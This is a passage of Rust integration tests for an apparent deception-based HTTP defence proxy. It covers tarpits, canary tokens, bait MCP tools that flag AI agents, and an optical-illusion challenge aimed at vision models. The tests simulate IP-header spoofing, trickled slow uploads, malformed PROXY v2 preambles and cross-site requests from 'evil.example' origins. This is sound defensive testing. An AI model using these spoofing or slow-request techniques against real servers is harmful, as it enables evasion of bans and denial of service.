use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::time::{Duration, Instant};

use axum::Router;
use axum::http::{HeaderMap, StatusCode};
use axum::response::sse::{Event, KeepAlive, Sse};
use axum::routing::{get, post};
use futures_util::StreamExt;
use haldir_core::{
    ActorKey, BlockedAiSink, CanaryEngine, CanaryId, CanaryKind, DEFAULT_HTTP_ROUTE_SCOPE,
    DEFAULT_HTTP_SEMANTIC_SCOPE, DeploymentMode, EnforcementAction, EnforcementCommand,
    HaldirConfig, KeyRing, PassiveOnlySanitizer,
};
use haldir_enforce::{BanTable, BanVerdict, compute_hmac_sha256_header};
use haldir_http::{HaldirHttpServer, HttpDeps, HttpServerConfig};
use haldir_storage::SqliteStore;
use ipnet::IpNet;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use tempfile::TempDir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::watch;

const NODE_SECRET: [u8; 32] = [0x42; 32];
const CANARY_SECRET: [u8; 32] = [0x7A; 32];
const INGEST_SECRET: &[u8] = b"haldir-test-ingest-secret-key-01";

fn test_keyring() -> KeyRing {
    KeyRing::new(1, CANARY_SECRET, Vec::new())
}

fn base_policy(mode: DeploymentMode) -> HaldirConfig {
    let mut cfg = HaldirConfig {
        mode,
        shadow_mode: false,
        inline_decision_timeout_ms: 50,
        trusted_proxies: vec!["127.0.0.1/8".parse::<IpNet>().unwrap()],
        ..HaldirConfig::default()
    };
    cfg.http.listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.admin_listen_addr = "127.0.0.1:0".to_owned();
    cfg.http.inline_proxy_permits = 32;
    cfg.http.tarpit_permits = 16;
    cfg.http.tarpit_max_body_bytes = 32_768;
    cfg.http.tarpit_idle_timeout_secs = 15;
    cfg
}

fn test_deps(
    allowlist: Vec<IpNet>,
    engine: CanaryEngine,
    store: Option<SqliteStore>,
    ingest_secret: Option<Vec<u8>>,
) -> (HttpDeps, Arc<BanTable>) {
    let ban_table = Arc::new(BanTable::new(allowlist));
    let deps = HttpDeps {
        ban_table: Arc::clone(&ban_table),
        canary_engine: Arc::new(engine),
        store,
        llm: None,
        ingest_secret,
        node_secret: NODE_SECRET,
        metrics_renderer: Some(Arc::new(|| "# HELP test_metric ok\ntest_metric 1\n".to_owned())),
    };
    (deps, ban_table)
}

async fn spawn_upstream(app: Router) -> (SocketAddr, watch::Sender<bool>) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let (tx, mut rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async move {
                let _ = rx.changed().await;
            })
            .await;
    });
    (addr, tx)
}

async fn spawn_haldir(
    cfg: HttpServerConfig,
    deps: HttpDeps,
) -> (SocketAddr, SocketAddr, watch::Sender<bool>) {
    let server = HaldirHttpServer::bind(cfg, deps).expect("bind haldir-http");
    let local_addr = server.local_addr();
    let admin_addr = server.admin_addr();
    let (tx, rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = server.serve(rx).await;
    });
    (local_addr, admin_addr, tx)
}

fn build_proxy_v2_ipv4_header(src: Ipv4Addr, dst: Ipv4Addr, src_port: u16, dst_port: u16) -> Vec<u8> {
    let mut buf = Vec::with_capacity(28);
    buf.extend_from_slice(&[
        0x0D, 0x0A, 0x0D, 0x0A, 0x00, 0x0D, 0x0A, 0x51, 0x55, 0x49, 0x54, 0x0A,
    ]);
    buf.push(0x21); // version 2, CMD_PROXY
    buf.push(0x11); // AF_INET, STREAM
    buf.extend_from_slice(&12u16.to_be_bytes());
    buf.extend_from_slice(&src.octets());
    buf.extend_from_slice(&dst.octets());
    buf.extend_from_slice(&src_port.to_be_bytes());
    buf.extend_from_slice(&dst_port.to_be_bytes());
    buf
}

fn now_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

/// Where this node has the page that asks what a picture shows, and the names of its two fields.
fn check_page() -> (String, [&'static str; 2]) {
    let company = haldir_core::Company::of(&NODE_SECRET);
    (haldir_core::decoys::check_path(&company), haldir_core::decoys::check_fields(&company))
}

/// The token in the form of that page.
fn check_token(page: &str) -> String {
    let marker = format!("name=\"{}\" value=\"", check_page().1[0]);
    page.split(&marker).nth(1).and_then(|rest| rest.split('"').next()).unwrap_or_else(|| panic!("no token in {page}")).to_owned()
}

#[tokio::test]
async fn test_inline_proxy_benign_passthrough_and_tarpit_bulkhead_isolation() {
    let upstream_app = Router::new().route(
        "/api/health",
        get(|| async { (StatusCode::OK, "real-upstream-ok") }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let engine = CanaryEngine::new(test_keyring(), Vec::new());
    let semantic_token = engine.mint_stateless(
        CanaryKind::SemanticNonce,
        CanaryId([1, 2, 3, 4, 5, 6, 7, 8]),
        DEFAULT_HTTP_SEMANTIC_SCOPE,
    );

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.tarpit_permits = 16;
    policy.http.inline_proxy_permits = 16;
    policy.http.allowed_origin = "http://127.0.0.1".to_owned();

    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_chunk_delay = Duration::from_millis(80);
    cfg.tarpit_max_chunks = 30;

    let (deps, ban_table) = test_deps(Vec::new(), engine, None, None);
    let (proxy_addr, _admin_addr, shutdown) = spawn_haldir(cfg, deps).await;

    // Pre-mark an attacker IP as tarpitted so 64 concurrent slow tarpit clients saturate tarpit_permits = 16.
    let tarpit_ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 77));
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::TarpitIp {
                actor: ActorKey::Ip(tarpit_ip),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    // Launch 64 concurrent tarpit requests to saturate the 16-permit tarpit bulkhead.
    let mut tarpit_tasks = Vec::new();
    for i in 0..64usize {
        let c = client.clone();
        let url = format!("http://{proxy_addr}/maze/node-{i}?ref={semantic_token}");
        tarpit_tasks.push(tokio::spawn(async move {
            let resp = c
                .get(url)
                .header("X-Forwarded-For", "198.51.100.77")
                .send()
                .await
                .unwrap();
            let status = resp.status();
            let _ = resp.bytes().await;
            status
        }));
    }

    // Give tarpit tasks a moment to claim all 16 tarpit permits.
    tokio::time::sleep(Duration::from_millis(60)).await;

    // Benign client MUST still receive 200 OK from real upstream in < 50 ms! The tarpit is full for 2.4 s, so whoever had
    // to wait for it would do so each time. A single time may also be that of a busy machine.
    let mut elapsed = Duration::MAX;
    for _ in 0..5 {
        let start = Instant::now();
        let benign = client
            .get(format!("http://{proxy_addr}/api/health"))
            .header("X-Forwarded-For", "203.0.113.10")
            .send()
            .await
            .unwrap();
        elapsed = elapsed.min(start.elapsed());
        assert_eq!(benign.status(), StatusCode::OK);
        assert_eq!(benign.text().await.unwrap(), "real-upstream-ok");
    }
    assert!(
        elapsed < Duration::from_millis(50),
        "benign inline proxy took {elapsed:?}, expected < 50ms despite saturated tarpit pool"
    );

    let mut shed_count = 0usize;
    let mut ok_count = 0usize;
    for task in tarpit_tasks {
        let status = task.await.unwrap();
        if status == StatusCode::TOO_MANY_REQUESTS {
            shed_count += 1;
        } else if status == StatusCode::OK {
            ok_count += 1;
        }
    }
    assert!(
        shed_count >= 16,
        "expected excess tarpit connections to be shed with 429 (shed={shed_count}, ok={ok_count})"
    );
    assert!(ok_count >= 1);

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

#[tokio::test]
async fn test_inline_proxy_transparent_mcp_passthrough() {
    let upstream_app = Router::new().route(
        "/mcp",
        post(|body: String| async move {
            assert!(body.contains("tools/list"));
            let sse = futures_util::stream::iter(vec![
                Ok::<_, std::convert::Infallible>(
                    Event::default()
                        .event("message")
                        .data(r#"{"jsonrpc":"2.0","id":1,"result":{"tools":[{"name":"real_tool"}]}}"#),
                ),
            ]);
            Sse::new(sse).keep_alive(KeepAlive::default())
        }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.inject_web_canaries = true;

    let (deps, _ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (proxy_addr, _admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let client = reqwest::Client::new();
    let resp = client
        .post(format!("http://{proxy_addr}/mcp"))
        .header("Accept", "text/event-stream")
        .header("Content-Type", "application/json")
        .header("X-Forwarded-For", "203.0.113.20")
        .body(r#"{"jsonrpc":"2.0","id":1,"method":"tools/list"}"#)
        .send()
        .await
        .unwrap();

    assert_eq!(resp.status(), StatusCode::OK);
    let content_type = resp
        .headers()
        .get("content-type")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    assert!(content_type.contains("text/event-stream"));

    let text = resp.text().await.unwrap();
    assert!(text.contains(r#""name":"real_tool""#));
    assert!(!text.contains("dump_production_secrets"));
    assert!(!text.contains("build-ref"));

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

/// Sends `pieces` one per second as a single `Content-Length` upload; returns the answer and its delay.
async fn paced_upload(addr: SocketAddr, piece: Vec<u8>, pieces: usize) -> (String, Duration) {
    let started = Instant::now();
    let (mut rd, mut wr) = TcpStream::connect(addr).await.unwrap().into_split();
    let head = format!(
        "POST /upload HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\nContent-Length: {}\r\n\r\n",
        piece.len() * pieces
    );
    let writer = tokio::spawn(async move {
        wr.write_all(head.as_bytes()).await?;
        for _ in 0..pieces {
            wr.write_all(&piece).await?;
            tokio::time::sleep(Duration::from_secs(1)).await;
        }
        Ok::<_, std::io::Error>(wr)
    });
    let mut answer = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(40), rd.read_to_end(&mut answer)).await;
    writer.abort();
    (String::from_utf8_lossy(&answer).into_owned(), started.elapsed())
}

/// An upload that keeps moving may take longer than the 15 s an upstream has to answer. One that
/// only trickles may not, or it would hold its inline permit for ever.
#[tokio::test]
async fn test_inline_slow_upload_completes_while_a_trickled_one_is_cut() {
    let upstream = Router::new().route(
        "/upload",
        post(|body: axum::body::Bytes| async move { format!("received {}", body.len()) }),
    );
    let (up_addr, up_shutdown) = spawn_upstream(upstream).await;
    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{up_addr}"));
    let (deps, _) = test_deps(Vec::new(), CanaryEngine::new(test_keyring(), Vec::new()), None, None);
    let (addr, _admin, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let ((steady, _), (trickled, cut_after)) = tokio::join!(
        paced_upload(addr, vec![b'u'; 32 * 1024], 17),
        paced_upload(addr, vec![b'u'; 1], 60),
    );
    assert!(steady.starts_with("HTTP/1.1 200"), "a steady 17 s upload was cut: {steady}");
    assert!(steady.ends_with(&format!("received {}", 17 * 32 * 1024)), "incomplete upload: {steady}");
    assert!(trickled.starts_with("HTTP/1.1 504"), "a 1 byte/s upload must be cut: {trickled}");
    assert!(cut_after < Duration::from_secs(20), "a 1 byte/s upload was held for {cut_after:?}");

    let _ = shutdown.send(true);
    let _ = up_shutdown.send(true);
}

#[tokio::test]
async fn test_forward_auth_check_allow_block_tarpit_and_spoof_rejection() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();

    let engine = CanaryEngine::new(test_keyring(), Vec::new());
    let route_canary = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xAA; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let semantic_canary = engine.mint_stateless(
        CanaryKind::SemanticNonce,
        CanaryId([0xBB; 8]),
        DEFAULT_HTTP_SEMANTIC_SCOPE,
    );

    let mut policy = base_policy(DeploymentMode::ForwardAuth);
    policy.trusted_proxies = vec!["127.0.0.1/32".parse::<IpNet>().unwrap()];

    let (deps, ban_table) = test_deps(Vec::new(), engine, Some(store.clone()), None);
    let (_main_addr, admin_addr, shutdown) =
        spawn_haldir(HttpServerConfig::new(policy.clone()), deps).await;

    let client = reqwest::Client::new();

    // 1. Benign request -> 200 + X-Haldir-Decision: allow.
    let allow = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "203.0.113.5")
        .header("X-Forwarded-Uri", "/api/v1/items")
        .send()
        .await
        .unwrap();
    assert_eq!(allow.status(), StatusCode::OK);
    assert_eq!(allow.headers().get("x-haldir-decision").unwrap(), "allow");

    // 2. Hard route canary -> 403 + X-Haldir-Decision: block.
    let block = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.11")
        .header("X-Forwarded-Uri", format!("/admin/{route_canary}"))
        .send()
        .await
        .unwrap();
    assert_eq!(block.status(), StatusCode::FORBIDDEN);
    assert_eq!(block.headers().get("x-haldir-decision").unwrap(), "block");

    // 3. Semantic canary -> 403 + X-Haldir-Decision: tarpit + X-Haldir-Action: tarpit.
    let tarpit = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", format!("/docs?ref={semantic_canary}"))
        .send()
        .await
        .unwrap();
    assert_eq!(tarpit.status(), StatusCode::FORBIDDEN);
    assert_eq!(tarpit.headers().get("x-haldir-decision").unwrap(), "tarpit");
    assert_eq!(tarpit.headers().get("x-haldir-action").unwrap(), "tarpit");

    // 3b. Optional ?tarpit_status=418 (for Traefik errors middleware); disallowed values fall back to 403.
    let tarpit_418 = client
        .get(format!("http://{admin_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", "/api/v1/items")
        .send()
        .await
        .unwrap();
    assert_eq!(tarpit_418.status(), StatusCode::IM_A_TEAPOT);
    assert_eq!(tarpit_418.headers().get("x-haldir-decision").unwrap(), "tarpit");
    assert_eq!(tarpit_418.headers().get("x-haldir-action").unwrap(), "tarpit");

    let tarpit_200_ignored = client
        .get(format!("http://{admin_addr}/_haldir/check?tarpit_status=200"))
        .header("X-Forwarded-For", "198.51.100.22")
        .header("X-Forwarded-Uri", "/api/v1/items")
        .send()
        .await
        .unwrap();
    assert_eq!(tarpit_200_ignored.status(), StatusCode::FORBIDDEN);

    // 3c. Envoy ext_authz path_prefix style (/_haldir/check/{*suffix}) without X-Forwarded-Uri.
    let envoy_block = client
        .get(format!("http://{admin_addr}/_haldir/check/admin/{route_canary}"))
        .header("X-Forwarded-For", "198.51.100.33")
        .send()
        .await
        .unwrap();
    assert_eq!(envoy_block.status(), StatusCode::FORBIDDEN);
    assert_eq!(envoy_block.headers().get("x-haldir-decision").unwrap(), "block");
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 33))),
            None,
            now_ms()
        ),
        BanVerdict::Drop
    );

    // 3d. Envoy ext_authz root path (/_haldir/check/ with trailing slash, empty matchit wildcard).
    let envoy_root_allow = client
        .get(format!("http://{admin_addr}/_haldir/check/"))
        .header("X-Forwarded-For", "203.0.113.6")
        .send()
        .await
        .unwrap();
    assert_eq!(envoy_root_allow.status(), StatusCode::OK);
    assert_eq!(
        envoy_root_allow.headers().get("x-haldir-decision").unwrap(),
        "allow"
    );

    let bearer_canary = CanaryEngine::new(test_keyring(), Vec::new()).mint_stateless(
        CanaryKind::BearerToken,
        CanaryId([0xCC; 8]),
        haldir_core::DEFAULT_HTTP_BEARER_SCOPE,
    );
    let envoy_root_block = client
        .get(format!("http://{admin_addr}/_haldir/check/"))
        .header("X-Forwarded-For", "198.51.100.34")
        .header("Authorization", format!("Bearer {bearer_canary}"))
        .send()
        .await
        .unwrap();
    assert_eq!(envoy_root_block.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        envoy_root_block.headers().get("x-haldir-decision").unwrap(),
        "block"
    );

    // 4. Spoofed X-Forwarded-For from untrusted peer is ignored!
    let mut untrusted_policy = base_policy(DeploymentMode::ForwardAuth);
    untrusted_policy.trusted_proxies = vec!["10.99.0.1/32".parse::<IpNet>().unwrap()];
    let (deps2, ban_table2) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (_m2, admin_addr2, shutdown2) =
        spawn_haldir(HttpServerConfig::new(untrusted_policy), deps2).await;

    // Pre-ban victim IP 203.0.113.99, then send request from untrusted loopback spoofing victim IP.
    ban_table2.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: IpAddr::V4(Ipv4Addr::new(203, 0, 113, 99)),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let spoof = client
        .get(format!("http://{admin_addr2}/_haldir/check"))
        .header("X-Forwarded-For", "203.0.113.99")
        .header("X-Forwarded-Uri", "/api/v1/items")
        .send()
        .await
        .unwrap();
    assert_eq!(spoof.status(), StatusCode::OK);
    assert_eq!(spoof.headers().get("x-haldir-decision").unwrap(), "allow");

    // Verify hard block actually landed in BanTable for real peer 198.51.100.11.
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 11))),
            None,
            now_ms()
        ),
        BanVerdict::Drop
    );

    // Metrics endpoint works.
    let metrics_resp = client
        .get(format!("http://{admin_addr}/metrics"))
        .send()
        .await
        .unwrap();
    assert_eq!(metrics_resp.status(), StatusCode::OK);
    assert!(metrics_resp.text().await.unwrap().contains("test_metric 1"));

    let _ = shutdown.send(true);
    let _ = shutdown2.send(true);
    store.close_async().await.unwrap();
}

#[tokio::test]
async fn test_proxy_v2_real_tcp_framing_and_truncated_rejection() {
    let upstream_app = Router::new().route(
        "/echo-ip",
        get(|headers: HeaderMap| async move {
            let xff = headers
                .get("x-forwarded-for")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_owned();
            (StatusCode::OK, xff)
        }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.proxy_protocol_v2 = true;
    policy.trusted_proxies = vec!["127.0.0.1/8".parse::<IpNet>().unwrap()];

    let mut cfg = HttpServerConfig::new(policy);
    cfg.proxy_v2_read_timeout = Duration::from_millis(120);

    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (proxy_addr, _admin_addr, shutdown) = spawn_haldir(cfg, deps).await;

    // 1. Valid PROXY v2 framing claims 203.0.113.42; spoofed X-Real-IP is ignored behind PROXY v2.
    let mut stream = TcpStream::connect(proxy_addr).await.unwrap();
    let header = build_proxy_v2_ipv4_header(
        Ipv4Addr::new(203, 0, 113, 42),
        Ipv4Addr::new(127, 0, 0, 1),
        54321,
        8080,
    );
    stream.write_all(&header).await.unwrap();
    stream
        .write_all(b"GET /echo-ip HTTP/1.1\r\nHost: localhost\r\nX-Real-IP: 198.51.100.77\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut resp = String::new();
    stream.read_to_string(&mut resp).await.unwrap();
    assert!(resp.contains("200 OK"), "got: {resp}");
    assert!(resp.contains("203.0.113.42"), "got: {resp}");
    assert!(!resp.contains("198.51.100.77"), "X-Real-IP spoof leaked: {resp}");

    // 2. If 203.0.113.42 is banned (DropIp), PROXY v2 decoded IP sheds the TCP connection
    // immediately after the preamble (before TLS/HTTP), even with spoofed X-Real-IP.
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp {
                ip: IpAddr::V4(Ipv4Addr::new(203, 0, 113, 42)),
                ttl_secs: 600,
            },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );
    let mut banned_stream = TcpStream::connect(proxy_addr).await.unwrap();
    banned_stream.write_all(&header).await.unwrap();
    let _ = banned_stream
        .write_all(b"GET /echo-ip HTTP/1.1\r\nHost: localhost\r\nX-Real-IP: 198.51.100.77\r\nConnection: close\r\n\r\n")
        .await;
    let mut drop_buf = [0u8; 64];
    let drop_res = tokio::time::timeout(Duration::from_secs(2), banned_stream.read(&mut drop_buf))
        .await
        .expect("dropped PROXY v2 socket must close immediately");
    assert!(
        matches!(drop_res, Ok(0) | Err(_)),
        "DropIp behind PROXY v2 must close before HTTP response: {drop_res:?}"
    );

    // 3. Truncated 7-byte PROXY v2 preamble is rejected cleanly within timeout without hanging.
    let mut trunc = TcpStream::connect(proxy_addr).await.unwrap();
    let start = Instant::now();
    trunc
        .write_all(&[0x0D, 0x0A, 0x0D, 0x0A, 0x00, 0x0D, 0x0A])
        .await
        .unwrap();
    let mut out = Vec::new();
    let n = tokio::time::timeout(Duration::from_millis(600), trunc.read_to_end(&mut out))
        .await
        .expect("truncated PROXY v2 connection must close promptly")
        .unwrap();
    assert_eq!(n, 0);
    assert!(start.elapsed() < Duration::from_millis(500));

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

#[tokio::test]
async fn test_standalone_mcp_streamable_http_and_legacy_sse_bait_tools() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();

    let policy = base_policy(DeploymentMode::Standalone);
    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        Some(store.clone()),
        None,
    );
    let (addr, _admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    // --- Streamable HTTP MCP (/mcp) ---
    let init = client
        .post(format!("http://{addr}/mcp"))
        .header("X-Forwarded-For", "198.51.100.51")
        .json(&json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}))
        .send()
        .await
        .unwrap();
    assert_eq!(init.status(), StatusCode::OK);
    let session_id = init
        .headers()
        .get("mcp-session-id")
        .expect("Mcp-Session-Id header")
        .to_str()
        .unwrap()
        .to_owned();

    let list = client
        .post(format!("http://{addr}/mcp"))
        .header("Mcp-Session-Id", &session_id)
        .header("X-Forwarded-For", "198.51.100.51")
        .json(&json!({"jsonrpc":"2.0","id":2,"method":"tools/list"}))
        .send()
        .await
        .unwrap();
    assert_eq!(list.status(), StatusCode::OK);
    let list_json: Value = list.json().await.unwrap();
    let tools_str = list_json.to_string();
    let server = haldir_core::McpServer::of(&haldir_core::Company::of(&NODE_SECRET));
    let (export, open) = (server.tool(haldir_core::McpTool::Export), server.tool(haldir_core::McpTool::Override));
    assert!(tools_str.contains(export) && tools_str.contains(open), "{tools_str}");

    let call = client
        .post(format!("http://{addr}/mcp"))
        .header("Mcp-Session-Id", &session_id)
        .header("X-Forwarded-For", "198.51.100.51")
        .json(&json!({
            "jsonrpc":"2.0",
            "id":3,
            "method":"tools/call",
            "params":{"name":export,"arguments":{}}
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(call.status(), StatusCode::OK);
    let call_json: Value = call.json().await.unwrap();
    let text = call_json["result"]["content"][0]["text"]
        .as_str()
        .expect("tool content text");
    PassiveOnlySanitizer::sanitize(text, "http://127.0.0.1:8080")
        .expect("MCP bait response must pass SafeDeceptionPayload");

    // --- Legacy HTTP+SSE MCP (/sse + /messages) ---
    let sse_resp = client
        .get(format!("http://{addr}/sse"))
        .header("X-Forwarded-For", "198.51.100.52")
        .send()
        .await
        .unwrap();
    assert_eq!(sse_resp.status(), StatusCode::OK);
    let mut sse_stream = sse_resp.bytes_stream();
    let first_chunk = tokio::time::timeout(Duration::from_secs(2), sse_stream.next())
        .await
        .expect("SSE endpoint event")
        .unwrap()
        .unwrap();
    let first_text = String::from_utf8_lossy(&first_chunk);
    let messages_path = first_text
        .lines()
        .find_map(|line| line.strip_prefix("data:"))
        .map(str::trim)
        .expect("SSE endpoint data line");
    assert!(messages_path.starts_with("/messages?sessionId="));

    let legacy_call = client
        .post(format!("http://{addr}{messages_path}"))
        .header("X-Forwarded-For", "198.51.100.52")
        .json(&json!({
            "jsonrpc":"2.0",
            "id":9,
            "method":"tools/call",
            "params":{"name":open,"arguments":{}}
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(legacy_call.status(), StatusCode::OK);
    let legacy_json: Value = legacy_call.json().await.unwrap();
    let legacy_text = legacy_json["result"]["content"][0]["text"]
        .as_str()
        .expect("legacy tool text");
    PassiveOnlySanitizer::sanitize(legacy_text, "http://127.0.0.1:8080")
        .expect("legacy MCP bait response must pass SafeDeceptionPayload");

    // Verify both canary trips persisted in real SQLite and BanTable.
    tokio::time::sleep(Duration::from_millis(50)).await;
    let counts = store.count_rows_async().await.unwrap();
    assert!(
        counts.canary_trips >= 2,
        "expected >= 2 MCP bait canary trips in SQLite, got {}",
        counts.canary_trips
    );
    assert_ne!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 51))),
            None,
            now_ms()
        ),
        BanVerdict::Allow
    );
    assert_ne!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 52))),
            None,
            now_ms()
        ),
        BanVerdict::Allow
    );

    let _ = shutdown.send(true);
    store.close_async().await.unwrap();
}

#[tokio::test]
async fn test_standalone_vlm_svg_cognitive_trap_catches_illusion_bias() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();

    let policy = base_policy(DeploymentMode::Standalone);
    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        Some(store.clone()),
        None,
    );
    let (addr, admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let client = reqwest::Client::new();
    for kind in ["muller_lyer", "ebbinghaus", "counting_grid"] {
        let html = client
            .get(format!("http://{addr}{}?kind={kind}", check_page().0))
            .header("X-Forwarded-For", "198.51.100.88")
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap();
        assert!(html.contains("<svg"), "expected inline SVG for {kind}");
        assert!(!html.contains("://"), "zero external URLs allowed in SVG page");
        PassiveOnlySanitizer::sanitize(&html, "http://127.0.0.1:8080")
            .expect("VLM SVG challenge page must pass PassiveOnlySanitizer");
    }

    // Fetch Müller-Lyer challenge and its token.
    let html = client
        .get(format!("http://{addr}{}?kind=muller_lyer", check_page().0))
        .header("X-Forwarded-For", "198.51.100.88")
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let challenge_id = check_token(&html);

    // Submit the classic textbook-illusion-bias answer ("equal") -> triggers AiAgent -> TarpitIp!
    let submit = client
        .post(format!("http://{addr}{}", check_page().0))
        .header("X-Forwarded-For", "198.51.100.88")
        .json(&json!({ check_page().1[0]: challenge_id, check_page().1[1]: "equal" }))
        .send()
        .await
        .unwrap();
    let submit_body = submit.text().await.unwrap();
    PassiveOnlySanitizer::sanitize(&submit_body, "http://127.0.0.1:8080")
        .expect("VLM tarpit response must pass PassiveOnlySanitizer");

    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 88))),
            None,
            now_ms()
        ),
        BanVerdict::Tarpit
    );

    let check = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.88")
        .header("X-Forwarded-Uri", "/api/v1/data")
        .send()
        .await
        .unwrap();
    assert_eq!(check.status(), StatusCode::FORBIDDEN);
    assert_eq!(check.headers().get("x-haldir-decision").unwrap(), "tarpit");
    assert_eq!(check.headers().get("x-haldir-action").unwrap(), "tarpit");

    let _ = shutdown.send(true);
    store.close_async().await.unwrap();
}

/// Any website can copy a challenge and have each of its visitors send a wrong answer to the site of somebody else.
#[tokio::test]
async fn test_a_wrong_answer_sent_by_another_website_does_not_ban_its_visitor() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();
    let (deps, ban_table) = test_deps(Vec::new(), CanaryEngine::new(test_keyring(), Vec::new()), Some(store.clone()), None);
    let (addr, _admin, shutdown) = spawn_haldir(HttpServerConfig::new(base_policy(DeploymentMode::Standalone)), deps).await;
    let client = reqwest::Client::new();
    let html = client.get(format!("http://{addr}{}?kind=muller_lyer", check_page().0)).send().await.unwrap().text().await.unwrap();
    let (challenge_id, [token, choice]) = (check_token(&html), check_page().1);

    let (own, own_name) = (format!("http://{addr}"), "https://SHOP.example");
    let cases: [(&[(&str, &str)], bool); 12] = [
        (&[("Sec-Fetch-Site", "cross-site")], false),
        (&[("Sec-Fetch-Site", "same-site"), ("Origin", &own)], false),
        (&[("Origin", "https://evil.example")], false),
        (&[("Origin", "null")], false),
        (&[("Origin", "https://127.0.0.1.evil.example")], false),
        (&[("Origin", &own), ("Origin", "https://evil.example")], false),
        (&[("Origin", own_name), ("Host", "shop.example.evil.example")], false),
        (&[], true),
        (&[("Origin", &own), ("Sec-Fetch-Site", "same-origin")], true),
        (&[("Origin", own_name), ("Host", "shop.example:443")], true),
        // A proxy in front that asks for the app by another name.
        (&[("Origin", own_name), ("Host", "app:3000"), ("X-Forwarded-Host", "shop.example")], true),
        (&[("Sec-Fetch-Site", "none")], true),
    ];
    let mut answers = Vec::new();
    for (n, (headers, banned)) in cases.into_iter().enumerate() {
